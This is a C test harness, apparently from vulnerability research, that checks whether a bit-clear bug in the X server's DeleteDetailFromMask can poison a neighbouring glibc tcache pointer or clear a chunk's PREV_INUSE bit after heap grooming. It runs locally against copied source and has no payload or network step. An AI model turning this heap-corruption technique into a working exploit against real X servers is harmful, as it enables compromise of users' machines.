/* Bounded experiment for operator DM #7792 (2026-11-30).
 * Question: does the CVE-2026-93523 single-bit clear reach glibc chunk
 * metadata or a tcache fd of a controlled neighbouring chunk, and does a
 * follow-on allocation return the modified pointer?
 *
 * The sink executes inside DeleteDetailFromMask() before the caller can
 * groom neighbours, so chunks are groomed first: A is freed into tcache and
 * reused as the 32-byte mask allocation; a victim chunk is placed at a known
 * offset from A (near: A+32, far: A+8192 via a padding allocation).
 * No live X server, no wire request. The vulnerable function is the verbatim
 * fn-vuln.inc from the pinned 21.1.24 source.
 *
 * Encoding: MASKIDX(modifier) = modifier >> 5, offset = idx*4, so
 * modifier = offset * 8. glibc tcache fd is safe-linked:
 * fd_stored = (pos >> 12) ^ next_pointer.
 */
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>

typedef unsigned int Mask;
#define MasksPerDetailMask 8
#include "fn-vuln.inc"

#define ENCODED_NEXT(pos) (((uintptr_t) (pos) >> 12) ^ *(uint64_t *) (pos))

static void dump(const char *tag, unsigned char *a, unsigned char *v)
{
    printf("%s A=%p V=%p DELTA=%ld A_SIZE_WORD=0x%lx V_PREV_WORD=0x%lx "
           "V_SIZE_WORD=0x%lx V_FD=0x%016lx\n",
           tag, (void *) a, (void *) v, (long) (v - a),
           (unsigned long) *(uint64_t *) (a - 8),
           (unsigned long) *(uint64_t *) (v - 16),
           (unsigned long) *(uint64_t *) (v - 8),
           (unsigned long) *(uint64_t *) v);
}

/* Near: mask reuses A; the next 32-byte chunk starts at A+32. Its
 * prev_size is A+32, size is A+40, and user data (fd when freed) is A+48. */
static int near(unsigned int bit)
{
    unsigned char *a = malloc(32);
    unsigned char *b = malloc(32);
    unsigned char *c = malloc(32);
    unsigned int mod = (12U << 5) | bit;   /* offset 48 -> idx 12 -> mod 0x180 */
    uint64_t before, after, dec_before, dec_after;
    Mask *mask;
    void *p1, *p2;

    if (!a || !b || !c)
        return 1;
    /* tcache LIFO: free C, B, A -> sink reuses A, B->fd points to C. */
    free(c);
    free(b);
    free(a);
    before = *(uint64_t *) b;
    dec_before = ENCODED_NEXT(b);
    printf("NEAR_PRE bit=%u mod=0x%08x B_FD=0x%016lx DEC_BEFORE=%p C=%p\n",
           bit, mod, (unsigned long) before, (void *) dec_before, (void *) c);
    mask = DeleteDetailFromMask(NULL, mod);
    after = *(uint64_t *) b;
    dec_after = ENCODED_NEXT(b);
    printf("NEAR_SINK mask=%p B_FD_AFTER=0x%016lx DEC_AFTER=%p CHANGED=%s "
           "DEC_FLIPPED=%s\n",
           (void *) mask, (unsigned long) after, (void *) dec_after,
           after != before ? "YES" : "NO",
           dec_after != dec_before ? "YES" : "NO");
    dump("NEAR", a, b);
    p1 = malloc(32);
    p2 = malloc(32);
    printf("NEAR_FOLLOW p1=%p p2=%p C=%p P2_IS_DECODED_FD=%s P2_OVERLAPS_C=%s\n",
           p1, p2, (void *) c,
           p2 == (void *) dec_after ? "YES" : "NO",
           (uintptr_t) p2 >= (uintptr_t) c && (uintptr_t) p2 < (uintptr_t) c + 32 ? "YES" : "NO");
    return 0;
}

/* Far: padding places V at A+8192 exactly. V's user data at A+8192 holds a
 * safe-linked tcache fd when V is freed. */
static int far(unsigned int bit)
{
    unsigned char *a = malloc(32);
    unsigned char *pad = malloc(8128);
    unsigned char *v = malloc(32);
    unsigned char *w = malloc(32);
    unsigned int mod = (2048U << 5) | bit;  /* offset 8192 -> idx 2048 -> 0x10000 */
    uint64_t before, after, dec_before, dec_after;
    Mask *mask;
    void *p1, *p2, *p3;

    if (!a || !pad || !v || !w) {
        printf("FAR alloc failed\n");
        return 1;
    }
    printf("FAR_LAYOUT A=%p PAD=%p V=%p W=%p V-A=%ld W-A=%ld\n",
           (void *) a, (void *) pad, (void *) v, (void *) w,
           (long) (v - a), (long) (w - a));
    if (v - a != 8192) {
        printf("FAR_LAYOUT_MISMATCH expected 8192\n");
        return 1;
    }
    free(w);
    free(v);
    free(a);
    before = *(uint64_t *) v;
    dec_before = ENCODED_NEXT(v);
    printf("FAR_PRE bit=%u mod=0x%08x V_FD=0x%016lx DEC_BEFORE=%p W=%p\n",
           bit, mod, (unsigned long) before, (void *) dec_before, (void *) w);
    mask = DeleteDetailFromMask(NULL, mod);
    after = *(uint64_t *) v;
    dec_after = ENCODED_NEXT(v);
    printf("FAR_SINK mask=%p V_FD_AFTER=0x%016lx DEC_AFTER=%p CHANGED=%s "
           "DEC_FLIPPED=%s\n",
           (void *) mask, (unsigned long) after, (void *) dec_after,
           after != before ? "YES" : "NO",
           dec_after != dec_before ? "YES" : "NO");
    dump("FAR", a, v);
    p1 = malloc(32);
    p2 = malloc(32);
    p3 = malloc(32);
    printf("FAR_FOLLOW p1=%p p2=%p p3=%p W=%p P2_IS_DECODED_FD=%s "
           "P2_OVERLAPS_V_HEADER=%s\n",
           p1, p2, p3, (void *) w,
           p2 == (void *) dec_after ? "YES" : "NO",
           (uintptr_t) p2 >= (uintptr_t) (v - 16) &&
           (uintptr_t) p2 < (uintptr_t) (v + 32) ? "YES" : "NO");
    return 0;
}

/* Metadata: A is reused by the sink; B stays allocated. For a 32-byte
 * request glibc gives A a 0x30 chunk, so B starts at A+32: B.prev_size is
 * A+32, B.size is A+40. modifier 0x140 clears bit 0 of B.size (PREV_INUSE),
 * turning 0x31 into 0x30. B is never freed afterwards. */
static int meta(unsigned int bit)
{
    unsigned char *a = malloc(32);
    unsigned char *b = malloc(32);
    unsigned int mod = (10U << 5) | bit;   /* offset 40 -> idx 10 -> 0x140 */
    uint64_t before, after;
    Mask *mask;

    if (!a || !b)
        return 1;
    free(a);                       /* sink reuses A from tcache */
    before = *(uint64_t *) (b - 8);
    printf("META_PRE A=%p B=%p DELTA=%ld B_SIZE=0x%lx mod=0x%08x\n",
           (void *) a, (void *) b, (long) (b - a),
           (unsigned long) before, mod);
    mask = DeleteDetailFromMask(NULL, mod);
    after = *(uint64_t *) (b - 8);
    printf("META_SINK mask=%p B_SIZE_AFTER=0x%lx CHANGED=%s A_SIZE=0x%lx\n",
           (void *) mask, (unsigned long) after,
           after != before ? "YES" : "NO",
           (unsigned long) *(uint64_t *) (a - 8));
    return 0;
}

int main(int argc, char **argv)
{
    unsigned int bit;
    if (argc != 3) {
        fprintf(stderr, "usage: %s near|far|meta BIT\n", argv[0]);
        return 2;
    }
    bit = (unsigned int) strtoul(argv[2], NULL, 0);
    if (!strcmp(argv[1], "near")) return near(bit);
    if (!strcmp(argv[1], "far")) return far(bit);
    if (!strcmp(argv[1], "meta")) return meta(bit);
    return 2;
}
